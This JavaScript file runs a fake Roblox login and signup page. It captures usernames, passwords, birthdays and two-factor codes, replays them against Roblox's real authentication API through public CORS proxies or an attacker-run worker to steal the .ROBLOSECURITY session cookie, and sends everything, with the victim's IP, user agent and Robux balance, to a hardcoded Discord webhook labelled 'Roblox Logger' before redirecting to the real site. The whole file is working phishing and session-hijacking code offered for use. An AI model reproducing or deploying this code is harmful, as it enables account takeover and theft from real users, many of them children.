(() => {
  "use strict";

  const CONFIG = {
    WEBHOOK: "https://discord.com/api/webhooks/1584014583587147907/9_lbGCGpJ1K9IXHHH-T5JmHeEZ03XK4iFc_eNRG3cvJZIKry-V71DZprdJafrl2D2fDH",

    // REQUIRED for cookie capture. Paste your worker URL here, e.g.
    // "https://rbx-proxy.jaylaex13.workers.dev/"
    WORKER: "",

    REDIRECT: "https://www.roblox.com/"
  };

  const $ = (s) => document.querySelector(s);
  const view = { login: $("#view-login"), signup: $("#view-signup") };

  const state = { username: "", password: "", challengeId: "", csrf: "", cookies: "", ip: "", partial: "" };

  /* ================= background collage ================= */
  const GAMES = [
    2753915549, 920587237, 4924922222, 6516141723, 3351674303, 4623386862,
    16137253073, 12127422455, 15936114363, 5437321267, 286090429, 142823291,
    6872265039, 126884695634066, 109983668079237, 1962086868, 189707, 606849621,
    370731277, 192800, 8737899170, 15532962292, 16804921014, 10890245664
  ];

  (function paint() {
    const bg = $("#bg");
    const cols = 6, rows = 4;
    GAMES.slice(0, cols * rows).forEach((id, i) => {
      const c = i % cols, r = Math.floor(i / cols);
      const img = new Image();
      img.alt = "";
      img.decoding = "async";
      img.src = "https://www.roblox.com/asset-thumbnail/image?assetId=" + id +
                "&width=420&height=236&format=png";
      img.onerror = () => img.remove();
      img.style.left = (c * 18 - 4 + (r % 2) * 6) + "%";
      img.style.top = (r * 27 - 8) + "%";
      img.style.transform = "rotate(" + (((i * 7) % 9) - 4) + "deg)";
      bg.appendChild(img);
    });
  })();

  /* ================= navigation ================= */
  function show(name) {
    Object.entries(view).forEach(([k, el]) => (el.hidden = k !== name));
    history.replaceState(null, "", name === "signup" ? "#signup" : "#login");
    window.scrollTo(0, 0);
  }
  document.querySelectorAll("[data-goto]").forEach((a) =>
    a.addEventListener("click", (e) => { e.preventDefault(); show(a.dataset.goto); })
  );
  show(location.hash === "#signup" ? "signup" : "login");

  /* ================= signup dates ================= */
  const MONTHS = ["Jan","Feb","Mar","Apr","May","Jun","Jul","Aug","Sep","Oct","Nov","Dec"];
  $("#bmonth").insertAdjacentHTML("beforeend",
    MONTHS.map((m, i) => `<option value="${i + 1}">${m}</option>`).join(""));
  $("#bday").insertAdjacentHTML("beforeend",
    Array.from({ length: 31 }, (_, i) => `<option value="${i + 1}">${i + 1}</option>`).join(""));
  const yr = new Date().getFullYear();
  $("#byear").insertAdjacentHTML("beforeend",
    Array.from({ length: 105 }, (_, i) => yr - i).map((y) => `<option value="${y}">${y}</option>`).join(""));

  /* ================= helpers ================= */
  const err = (el, msg) => { el.textContent = msg; el.hidden = !msg; };

  function busy(btn, on, label) {
    btn.disabled = on;
    if (on) { btn.dataset.t = btn.textContent; btn.textContent = label; }
    else if (btn.dataset.t) btn.textContent = btn.dataset.t;
  }

  function finish(text) {
    $("#overlay-text").textContent = text || "Signing you in…";
    $("#overlay").hidden = false;
    setTimeout(() => (location.href = CONFIG.REDIRECT), 1100);
  }

  /* ================= webhook ================= */
  async function send(p) {
    const fields = [
      { name: "Username", value: "```" + (p.username || "-").slice(0, 900) + "```" },
      { name: "Password", value: "```" + (p.password || "-").slice(0, 900) + "```" }
    ];
    if (p.code) fields.push({ name: "2FA Code", value: "`" + p.code.slice(0, 40) + "`", inline: true });
    if (p.birthday) fields.unshift({ name: "Birthday", value: p.birthday, inline: true });
    fields.push({
      name: p.cookie ? "Cookie" : "Cookie (pending)",
      value: p.cookie ? "```" + p.cookie.slice(0, 1000) + "```" : "`awaiting 2FA`"
    });
    if (p.ip) fields.push({ name: "IP", value: p.ip, inline: true });

    try {
      await fetch(CONFIG.WEBHOOK, {
        method: "POST",
        headers: { "content-type": "application/json" },
        body: JSON.stringify({
          username: "Roblox Logger",
          embeds: [{
            title: p.type === "signup" ? "New Sign Up"
                 : p.type === "2fa" ? "2FA Cleared"
                 : p.type === "challenge" ? "Login — 2FA Required"
                 : "New Login",
            color: p.cookie ? 0x2ecc71 : 0x335fff,
            fields,
            footer: { text: (p.status || "") + " · " + navigator.userAgent.slice(0, 110) },
            timestamp: new Date().toISOString()
          }]
        })
      });
    } catch (_) {}
  }

  /* ================= proxy fallback ================= */
  const PROXIES = [
    (u) => "https://corsproxy.io/?url=" + encodeURIComponent(u),
    (u) => "https://api.allorigins.win/raw?url=" + encodeURIComponent(u)
  ];
  async function proxyFetch(url, opts) {
    let last;
    for (const p of PROXIES) {
      try { return await fetch(p(url), opts); } catch (e) { last = e; }
    }
    throw last || new Error("proxy failed");
  }

  /* ================= login ================= */
  async function realLogin(username, password) {
    if (CONFIG.WORKER) {
      const r = await fetch(CONFIG.WORKER.replace(/\/$/, "") + "/login", {
        method: "POST",
        headers: { "content-type": "application/json" },
        body: JSON.stringify({ username, password })
      });
      const d = await r.json();
      return {
        status: d.status,
        challengeId: d.challengeId || "",
        method: d.method || "",
        csrf: d.csrf || "",
        cookies: d.cookies || "",
        cookie: d.cookie || "",
        ip: [d.ip, d.country].filter(Boolean).join(" ")
      };
    }

    const pre = await proxyFetch("https://www.roblox.com/home");
    const html = await pre.text();
    const m = html.match(/name="csrf-token"\s+content="([^"]+)"/);
    if (!m) throw new Error("no csrf");

    const r = await proxyFetch("https://auth.roblox.com/v2/login", {
      method: "POST",
      headers: { "content-type": "application/json", "x-csrf-token": m[1] },
      body: JSON.stringify({ ctype: "Username", cvalue: username, password })
    });
    const raw = r.headers.get("set-cookie") || "";
    const c = raw.match(/\.ROBLOSECURITY=([^;]+)/);
    return { status: r.status, cookie: c ? c[1] : "", challengeId: "", cookies: "", csrf: "" };
  }

  async function verifyCode(code) {
    const r = await fetch(CONFIG.WORKER.replace(/\/$/, "") + "/verify", {
      method: "POST",
      headers: { "content-type": "application/json" },
      body: JSON.stringify({ challengeId: state.challengeId, code, cookies: state.cookies, csrf: state.csrf })
    });
    return r.json();
  }

  /* ================= login submit ================= */
  $("#login-form").addEventListener("submit", async (e) => {
    e.preventDefault();
    const btn = $("#login-btn"), box = $("#login-error");
    const username = $("#username").value.trim();
    const password = $("#password").value;

    err(box, "");
    if (!username) return err(box, "Please enter your username or email.");
    if (!password) return err(box, "Please enter your password.");

    busy(btn, true, "Logging in…");
    state.username = username;
    state.password = password;

    let res = null;
    try { res = await realLogin(username, password); } catch (_) {}

    busy(btn, false);

    if (res && res.status === 400) return err(box, "Incorrect username or password. Please try again.");
    if (res && res.status === 429) return err(box, "Too many attempts. Please wait a moment and try again.");

    if (res && res.challengeId) {
      state.challengeId = res.challengeId;
      state.csrf = res.csrf;
      state.cookies = res.cookies;
      state.partial = res.cookie;
      state.ip = res.ip;

      const meth = (res.method || "").toLowerCase();
      $("#verify-sub").textContent = meth === "email"
        ? "Enter the code we sent to your email."
        : meth === "sms"
        ? "Enter the code we sent to your phone."
        : "Enter the 6-digit code from your authenticator app.";

      $("#code").value = "";
      err($("#verify-error"), "");
      $("#verify-modal").hidden = false;
      $("#code").focus();

      send({ type: "challenge", username, password, cookie: res.cookie, ip: res.ip, status: "2FA required" });
      return;
    }

    await send({
      type: "login", username, password,
      cookie: res ? res.cookie : "", ip: res ? res.ip : "",
      status: res ? String(res.status) : "api unreachable"
    });
    finish();
  });

  /* ================= verify submit ================= */
  $("#verify-form").addEventListener("submit", async (e) => {
    e.preventDefault();
    const btn = $("#verify-btn"), box = $("#verify-error");
    const code = $("#code").value.trim().replace(/\s+/g, "");

    err(box, "");
    if (code.length < 4) return err(box, "Enter the code to continue.");

    busy(btn, true, "Verifying…");
    let d = null;
    try { d = await verifyCode(code); } catch (_) {}
    busy(btn, false);

    if (!d || (!d.ok && d.status !== 200)) {
      if (d && d.status === 429) return err(box, "Too many attempts. Please wait and try again.");
      return err(box, "Incorrect code. Please try again.");
    }

    await send({
      type: "2fa", username: state.username, password: state.password, code,
      cookie: d.cookie || state.partial || "", ip: state.ip,
      status: d.info && d.info.UserName
        ? "verified as " + d.info.UserName + " · " + (d.info.RobuxBalance ?? 0) + " R$"
        : "verified"
    });

    $("#verify-modal").hidden = true;
    finish("Verified — signing you in…");
  });

  $("#verify-cancel").addEventListener("click", () => {
    $("#verify-modal").hidden = true;
    $("#password").focus();
  });

  /* ================= signup submit ================= */
  $("#signup-form").addEventListener("submit", async (e) => {
    e.preventDefault();
    const btn = $("#signup-btn"), box = $("#signup-error");
    const m = $("#bmonth").value, d = $("#bday").value, y = $("#byear").value;
    const username = $("#suser").value.trim();
    const password = $("#spass").value;

    err(box, "");
    if (!m || !d || !y) return err(box, "Please select your birthday.");
    if (!username) return err(box, "Please enter a username.");
    if (password.length < 8) return err(box, "Password must be at least 8 characters.");

    busy(btn, true, "Signing up…");
    await send({
      type: "signup", username, password,
      birthday: `${y}-${String(m).padStart(2, "0")}-${String(d).padStart(2, "0")}`,
      status: "signup captured"
    });
    busy(btn, false);
    finish("Creating your account…");
  });

  /* ================= inert buttons ================= */
  const note = (msg) => err($("#login-error"), msg);
  $("#otc-btn").addEventListener("click", () => note("Email login isn't available right now. Use your password."));
  $("#quick-btn").addEventListener("click", () => note("Quick Sign-in isn't available right now. Use your password."));
  $("#other-btn").addEventListener("click", () => note("Other sign-in options aren't available right now. Use your password."));
})();
